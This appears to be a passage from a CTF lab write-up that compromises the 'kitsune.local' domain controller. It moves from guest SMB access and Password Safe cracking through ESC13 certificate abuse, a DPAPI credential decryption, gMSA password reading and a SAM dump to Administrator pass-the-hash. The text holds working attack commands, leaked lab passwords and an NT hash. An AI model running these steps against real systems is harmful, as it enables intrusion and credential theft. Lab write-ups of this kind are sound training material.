	fr--r--r--                3 Mon Jan  1 05:53:28 1601	LSM_API_service
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-398-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	TermSrv_API_service
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	Ctx_WinStation_API_service
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	atsvc
	fr--r--r--                8 Mon Jan  1 05:53:28 1601	wkssvc
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-2d0-1
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	SessEnvPublicRpc
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	eventlog
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-870-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-44c-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-598-0
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	RpcProxy\49672
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	7cfa110a02ba588c
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	RpcProxy\593
	fr--r--r--                6 Mon Jan  1 05:53:28 1601	srvsvc
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	winreg
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	netdfs
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-2ac-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-bb8-0
	fr--r--r--                4 Mon Jan  1 05:53:28 1601	W32TIME_ALT
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-b90-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	PSHost.134408335663737906.624.DefaultAppDomain.wsmprovhost
	fr--r--r--                3 Mon Jan  1 05:53:28 1601	cert
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	Winsock2\CatalogChangeListener-aa4-0
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	PIPE_EVENTROOT\CIMV2SCM EVENT PROVIDER
	fr--r--r--                1 Mon Jan  1 05:53:28 1601	PSHost.134408335902940533.4768.DefaultAppDomain.wsmprovhost
	NETLOGON                                          	NO ACCESS	Logon server share
	SYSVOL                                            	NO ACCESS	Logon server share
[*] Closed 1 connections
```

* since we don’t have any creds we use `guest creds` and try to authenticate with smb and list shares
* we could see that we have file called `logins.psafe3` and download it

```
smbmap -u guest -p '' -H 10.1.153.9 --download ./Files/logins.psafe3
```

```
└─# smbmap -u guest -p '' -H 10.1.153.9 --download ./Files/logins.psafe3

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB
[*] Established 1 SMB connections(s) and 1 authenticated session(s)
[+] Starting download: Files\logins.psafe3 (840 bytes)
[+] File output to: /home/akhilbangaru/Hack_Smarter/Kitsune/10.1.153.9-Files_logins.psafe3
[*] Closed 1 connections

```

#### Cracking

```
 pwsafe2john 10.1.153.9-Files_logins.psafe3 > hash_psafe3.txt
```

* we use `pwsafe2john` for a crackable hash for john

```
john hash_psafe3.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
└─# john hash_psafe3.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (pwsafe, Password Safe [SHA256 512/512 AVX-512 16x])
Cost 1 (iteration count) is 327680 for all loaded hashes
Will run 32 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
<REDACTED>       (10.1.153.9-Files_login)
1g 0:00:00:34 DONE (2026-12-04 10:31) 0.02889g/s 1893p/s 1893c/s 1893C/s 123456..sabrina7
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

![pwsafe login](<../.gitbook/assets/image (8).png>)

* we find 3 creds

![pwsafe creds](<../.gitbook/assets/image 1 (7).png>)

## Access as ranch

* we test whether these creds work or not using `nxc`

```
nxc smb 10.1.153.9 -u ranch -p '<REDACTED>' --shares
```

```
└─# nxc smb 10.1.153.9 -u ranch -p '<REDACTED>' --shares
SMB         10.1.153.9      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:kitsune.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.153.9      445    DC01             [+] kitsune.local\ranch:R@nch2026!
SMB         10.1.153.9      445    DC01             [*] Enumerated shares
SMB         10.1.153.9      445    DC01             Share           Permissions     Remark
SMB         10.1.153.9      445    DC01             -----           -----------     ------
SMB         10.1.153.9      445    DC01             ADMIN$                          Remote Admin
SMB         10.1.153.9      445    DC01             C$                              Default share
SMB         10.1.153.9      445    DC01             Files           READ,WRITE      Global file share
SMB         10.1.153.9      445    DC01             IPC$            READ            Remote IPC
SMB         10.1.153.9      445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.153.9      445    DC01             SYSVOL          READ            Logon server share
```

### Bloodhound

```
bloodhound-python -d kitsune.local -u ranch -p '<REDACTED>' -ns 10.1.153.9 -c all
```

```
└─# bloodhound-python -d kitsune.local -u ranch -p '<REDACTED>' -ns 10.1.153.9 -c all
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: kitsune.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.kitsune.local
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.kitsune.local
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 10 users
INFO: Found 57 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.kitsune.local
INFO: Done in 01M 08S
```

![Domain Users of kitsune.local](<../.gitbook/assets/image 2 (7).png>)

* we mark the user `ranch` as owned
* but we couldn’t find any interesting relationships from `ranch`

## Access as schlop

### certipy-ad

```
certipy-ad find -u ranch -p '<REDACTED>' -dc-ip 10.1.153.9 -vulnerable -stdout
```

```
└─# certipy-ad find -u ranch -p '<REDACTED>' -dc-ip 10.1.153.9 -vulnerable -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 16 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'kitsune-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'kitsune-DC01-CA'
[*] Checking web enrollment for CA 'kitsune-DC01-CA' @ 'DC01.kitsune.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : kitsune-DC01-CA
    DNS Name                            : DC01.kitsune.local
    Certificate Subject                 : CN=kitsune-DC01-CA, DC=kitsune, DC=local
    Certificate Serial Number           : 23E87814E94E648848405CFD9514BD14
    Certificate Validity Start          : 2026-10-12 21:14:31+00:00
    Certificate Validity End            : 2125-10-12 21:24:31+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : KITSUNE.LOCAL\Administrators
      Access Rights
        ManageCa                        : KITSUNE.LOCAL\Administrators
                                          KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Enterprise Admins
        ManageCertificates              : KITSUNE.LOCAL\Administrators
                                          KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Enterprise Admins
        Enroll                          : KITSUNE.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : Kitsune-User
    Display Name                        : Kitsune-User
    Certificate Authorities             : kitsune-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireEmail
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 99 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 4096
    Template Created                    : 2026-10-12T22:12:00+00:00
    Template Last Modified              : 2026-10-13T00:52:56+00:00
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.10863307.14988779.16010669.3757508.10421200.134.6077557.15214621
    Linked Groups                       : CN=HelpDesk,CN=Users,DC=kitsune,DC=local
    Permissions
      Enrollment Permissions
        Enrollment Rights               : KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Domain Users
                                          KITSUNE.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : KITSUNE.LOCAL\Administrator
        Full Control Principals         : KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Enterprise Admins
        Write Owner Principals          : KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Enterprise Admins
        Write Dacl Principals           : KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Enterprise Admins
        Write Property Enroll           : KITSUNE.LOCAL\Domain Admins
                                          KITSUNE.LOCAL\Domain Users
                                          KITSUNE.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : KITSUNE.LOCAL\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=HelpDesk,CN=Users,DC=kitsune,DC=local'.
```

* we find `esc13` vuln in adcs

#### Exploitation

```
certipy-ad req -u ranch -p 'R@nch2026!' -dc-ip 10.1.153.9 -template Kitsune-User -ca kitsune-DC01-CA -target dc01.kitsune.local
```

```
└─# certipy-ad req -u ranch -p 'R@nch2026!' -dc-ip 10.1.153.9 -template Kitsune-User -ca kitsune-DC01-CA -target dc01.kitsune.local
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 18
[-] Got error while requesting certificate: code: 0x80094811 - CERTSRV_E_KEY_LENGTH - The public key does not meet the minimum size required by the specified certificate template.
Would you like to save the private key? (y/N): Y
[*] Saving private key to '18.key'
[*] Wrote private key to '18.key'
[-] Failed to request certificate
```

* I have asked chatgpt about this error it said to add this parameter `-key-size 4096` the explaination was the the public key size is small

```
certipy-ad req -u ranch -p 'R@nch2026!' -dc-ip 10.1.153.9 -template Kitsune-User -ca kitsune-DC01-CA -target DC01.kitsune.local -key-size 4096
```

```
└─# certipy-ad req -u ranch -p 'R@nch2026!' -dc-ip 10.1.153.9 -template Kitsune-User -ca kitsune-DC01-CA -target DC01.kitsune.local -key-size 4096
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'ranch@kitsune.local'
[*] Certificate object SID is 'S-1-5-21-3773590124-4237107295-2360938966-1103'
[*] Saving certificate and private key to 'ranch.pfx'
[*] Wrote certificate and private key to 'ranch.pfx'
```

* we authenticate to get the `.ccache` with the perms over the group `helpdesk`

```
certipy-ad auth -pfx ranch.pfx -dc-ip 10.1.153.9
```

```
└─# certipy-ad auth -pfx ranch.pfx -dc-ip 10.1.153.9
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'ranch@kitsune.local'
[*]     Security Extension SID: 'S-1-5-21-3773590124-4237107295-2360938966-1103'
[*] Using principal: 'ranch@kitsune.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ranch.ccache'
[*] Wrote credential cache to 'ranch.ccache'
[*] Trying to retrieve NT hash for 'ranch'
[*] Got hash for 'ranch@kitsune.local': <REDACTED>

```

* we export it to our `KRB5CCNAME`

```
└─# export KRB5CCNAME=ranch.ccache
```

![HelpDesk group has generic all perms over schlop](<../.gitbook/assets/image 3 (6).png>)

* we change the password of the user `schlop` with our user `ranch` which has perms from `helpdesk` group
* we use kerberos authentication to perform this action

```
└─# bloodyad --host DC01.kitsune.local -d kitsune.local -u ranch -k set password schlop password
[+] Password changed successfully!
```

#### user.txt

* we login using `evil-winrm` as the user `schlop` with our password we set `password`

```
└─# evil-winrm -i dc01.kitsune.local -u schlop -p password

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\schlop\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\schlop\Desktop> type user.txt
  ,-.       _,---._ __  / \
 /  )    .-'       `./ /   \
(  (   ,'            `/    /|
 \  `-"             \'\   / |
  `.              ,  \ \ /  |
   /`.          ,'-`----Y   |
  (            ;        |   '
  |  ,-.    ,-'         |  /
  |  | (   |       yay! | /
  )  |  \  `.___________|/
  `--'   `--'

HSM{<REDACTED>}
```

## Access as pebble

* we find a `.cred` file on the `documents` folder

```
*Evil-WinRM* PS C:\Users\schlop\Desktop> cd ../Documents
*Evil-WinRM* PS C:\Users\schlop\Documents> dir

    Directory: C:\Users\schlop\Documents

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----        10/13/2026   2:37 AM           1770 networkAuth.cred

*Evil-WinRM* PS C:\Users\schlop\Documents> type "C:/Users/schlop/Documents/networkAuth.cred"
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">pebble</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000015eb4da53276741952d904a69c440310000000002000000000010660000000100002000000041903d6d7ae4fa86dd56bfe8741f4a15c9e2226d386f88f6aec7f15a5779f3e6000000000e8000000002000020000000b3604d46abd67313eb9a551d3b289c48c922bada4680807c9b7556e0633f19b920000000ae67f87d8559a61c20268cde4649e3538e0c15a7e7153c33e2fc6f7b13c713a44000000064462a2ea8ee6b2bccf09125fa86779431d4ccea0c9a30f2a325239c4199e26982ae745497a01016f90238173a2eb540b47410a39f97e8cb89c8d3ca14bcc8d7</SS>
    </Props>
  </Obj>
</Objs>
```

* since its `dpapi` encrypted with user `schlop` we decrypt it

```
*Evil-WinRM* PS C:\Users\schlop\Documents> $pass = import-clixml -path "C:/Users/schlop/Documents/networkAuth.cred"
*Evil-WinRM* PS C:\Users\schlop\Documents> $pass.getnetworkcredential().password
<REDACTED>
```

## Access as svc\_gmsa$

![pebble member of IT group has ReadGSMSPassword perms over the user svc\_gmsa$](<../.gitbook/assets/Screenshot From 2026-12-06 00-23-21.png>)

* The user `pebble` is member of `IT` group which has `ReadGMSAPassword` perms on the user `svc_gmsa$`
* we use `nxc` to get the ntlm hash of the user `svc_gmsa$`

```
└─# nxc ldap DC01.kitsune.local -u pebble -p 'PebbleIs47!' --gmsa
LDAP        10.1.153.9      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:kitsune.local) (signing:Enforced) (channel binding:Never)
LDAP        10.1.153.9      389    DC01             [+] kitsune.local\pebble:PebbleIs47!
LDAP        10.1.153.9      389    DC01             [*] Getting GMSA Passwords
LDAP        10.1.153.9      389    DC01             Account: svc_gmsa$            NTLM: <REDACTED>     PrincipalsAllowedToReadPassword: IT
```

![svc\_gmsa$ is a member of Backup Operators](<../.gitbook/assets/image 5 (6).png>)

* we use nxc module `backup_operator` to get `sam` of the system

```
nxc smb 10.1.153.9 -u 'svc_gmsa$' -H 'b8696283f6628ac0ccee1434a519ba06' -M backup_operator
```

```
└─# nxc smb 10.1.153.9 -u 'svc_gmsa$' -H 'b8696283f6628ac0ccee1434a519ba06' -M backup_operator
SMB         10.1.153.9      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:kitsune.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.153.9      445    DC01             [+] kitsune.local\svc_gmsa$:b8696283f6628ac0ccee1434a519ba06
BACKUP_O... 10.1.153.9      445    DC01             [*] Triggering RemoteRegistry to start through named pipe...
BACKUP_O... 10.1.153.9      445    DC01             Saved HKLM\SAM to \\10.1.153.9\SYSVOL\SAM
BACKUP_O... 10.1.153.9      445    DC01             Saved HKLM\SYSTEM to \\10.1.153.9\SYSVOL\SYSTEM
BACKUP_O... 10.1.153.9      445    DC01             Saved HKLM\SECURITY to \\10.1.153.9\SYSVOL\SECURITY
SMB         10.1.153.9      445    DC01             [*] Copying "SAM" to "/root/.nxc/logs/DC01_10.1.153.9_2026-12-03_234619.SAM"
SMB         10.1.153.9      445    DC01             [+] File "SAM" was downloaded to "/root/.nxc/logs/DC01_10.1.153.9_2026-12-03_234619.SAM"
SMB         10.1.153.9      445    DC01             [*] Copying "SECURITY" to "/root/.nxc/logs/DC01_10.1.153.9_2026-12-03_234619.SECURITY"
SMB         10.1.153.9      445    DC01             [-] Error writing file "SECURITY" from share "SYSVOL": The NETBIOS connection with the remote host timed out.
SMB         10.1.153.9      445    DC01             [*] Copying "SYSTEM" to "/root/.nxc/logs/DC01_10.1.153.9_2026-12-03_234619.SYSTEM"
SMB         10.1.153.9      445    DC01             [-] Error writing file "SYSTEM" from share "SYSVOL": The NETBIOS connection with the remote host timed out.
BACKUP_O... 10.1.153.9      445    DC01             [-] Fail to dump the sam and lsa: [Errno 2] No such file or directory: '/root/.nxc/logs/DC01_10.1.153.9_2026-12-03_234619.SYSTEM'
BACKUP_O... 10.1.153.9      445    DC01             [*] Use the domain admin account to clean the file on the remote host
BACKUP_O... 10.1.153.9      445    DC01             [*] netexec smb dc_ip -u user -p pass -x "del C:\Windows\sysvol\sysvol\SECURITY && del C:\Windows\sysvol\sysvol\SAM && del C:\Windows\sysvol\sysvol\SYSTEM" 
```

* i was not able to fix the error by

```
netexec smb dc_ip -u user -p pass -x "del C:\Windows\sysvol\sysvol\SECURITY && del C:\Windows\sysvol\sysvol\SAM && del C:\Windows\sysvol\sysvol\SYSTEM" 
```

* so i have downloaded it manually

```
smbclient //10.1.153.9/SYSVOL -U 'kitsune.local/svc_gmsa$' --pw-nt-hash
```

```
└─# smbclient //10.1.153.9/SYSVOL -U 'kitsune.local/svc_gmsa$' --pw-nt-hash
Password for [KITSUNE.LOCAL\svc_gmsa$]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Dec  3 23:46:29 2026
  ..                                  D        0  Mon Oct 12 13:50:36 2026
  kitsune.local                      Dr        0  Mon Oct 12 13:50:36 2026
  SAM                                 A    28672  Thu Dec  3 23:46:25 2026
  SECURITY                            A    36864  Thu Dec  3 23:46:29 2026
  SYSTEM                              A 19251200  Thu Dec  3 23:46:27 2026

		12974591 blocks of size 4096. 4011530 blocks available
smb: \> get SAM
getting file \SAM of size 28672 as SAM (21.8 KiloBytes/sec) (average 21.8 KiloBytes/sec)
smb: \> get SECURITY
getting file \SECURITY of size 36864 as SECURITY (30.1 KiloBytes/sec) (average 30.1 KiloBytes/sec)
smb: \> get SYSTEM
getting file \SYSTEM of size 19251200 as SYSTEM (2490.1 KiloBytes/sec) (average 2490.1 KiloBytes/sec)
smb: \> exit
```

## Shell as Administrator

* Using the `sam` and `system` we run `secretsdump`

```
impacket-secretsdump -sam SAM -system SYSTEM local
```

```
└─# impacket-secretsdump -sam SAM -system SYSTEM local
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x3b61a7e10112dd9303cba2228589d145
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:<REDACTED>:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Cleaning up...
```

### root.txt

```
evil-winrm -i 10.1.153.9 -u Administrator -H '<REDACTED>'
```

```
└─# evil-winrm -i 10.1.153.9 -u Administrator -H '<REDACTED>'                                                                            

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
......................................................................
......................................................................
......................................................................
................................-%@@%-................................
.............................:%@@@@@@@@%:.............................
............................*@@@@@@@@@@@@#............................
...........................%@@@@@@@@@@@@@@@...........................
..........................@@@@@@@@@@@@@@@@@@:.........................
.........................@@@@@%#=-::-=#%@@@@@:........................
........................#@%+-=++=:..:=+++-=%@#........................
.......................=@%@@@-..:*@@#:..-@@@@@+.......................
.......................#@@@@##:::%--%:::##@@@@#.......................
.......................-@@@@+.:::....:::.+@@@@-.......................
........................:@@@@-..........-@@@@:........................
.......................-##*@@@#........#@@@*##=.......................
....................-@@@@@@%%@@@%+::+%@@@%%@@@@@@-....................
...................%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%...................
..................%@@@=------------------------=@@@%..................
.................*@@@#..........................%@@@+.................
.................@@@@@..........................@@@@@.................
................+@@@@@:..........*@@#..........:@@@@@+................
................#@@@@@=..........:@@-..........=@@@@@#................
................*@@@@@*........ranch...........*@@@@@*................
......................%.......obtained.........@......................
......................=@@@@@@@@@@@@@@@@@@@@@@@@=......................
......................................................................

HSM{<REDACTED>}
```

## Secretsdump for fun

```
impacket-secretsdump kitsne.local/Administrator@10.1.153.9 -hashes <REDACTED>
```

![secretsdump](<../.gitbook/assets/image 6 (4).png>)

<figure><img src="../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>
